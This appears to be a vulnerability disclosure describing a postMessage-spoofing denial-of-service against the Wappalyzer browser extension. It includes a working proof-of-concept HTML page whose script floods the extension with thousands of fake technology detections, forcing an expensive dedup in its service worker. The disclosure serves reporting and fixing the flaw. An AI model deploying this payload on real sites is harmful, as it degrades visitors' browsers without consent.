While doing a pentest and trying to exploit a postMessage vulnerability in a real target, I noticed that Wappalyzer also uses postMessage to populate the technologies detected in the web page. Since it cannot enforce a strict origin policy, as both the injected script and the attacking page share the same window context, it is possible to spoof the response and inject 6500+ fake technology detections at once, causing the extension service worker to perform an O(n²) dedup operation on the inflated list.

> index.html
```html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Wappalyzer DoS</title>
</head>
<body>
  <h2>Wappalyzer postMessage DoS</h2>

<script>
window.addEventListener('message', function intercept(event) {
  const data = event.data

  if (!data?.wappalyzer?.technologies) return

  const payload = data.wappalyzer.technologies
    .filter(({ chains }) => chains?.length)
    .flatMap(({ name, chains }) =>             
      chains.flatMap(chain => [
        { name, chain, value: true },
        { name, chain, value: 'true' },
        { name, chain, value: [] },
        { name, chain, value: 1 },
      ])                                       
    )

  window.postMessage({ wappalyzer: { js: payload } }, '*')
})
</script>
</body>
</html>
```

<img width="661" height="640" alt="image" src="https://github.com/user-attachments/assets/015ae689-1f9f-42f6-8333-359f46a1b96e" />
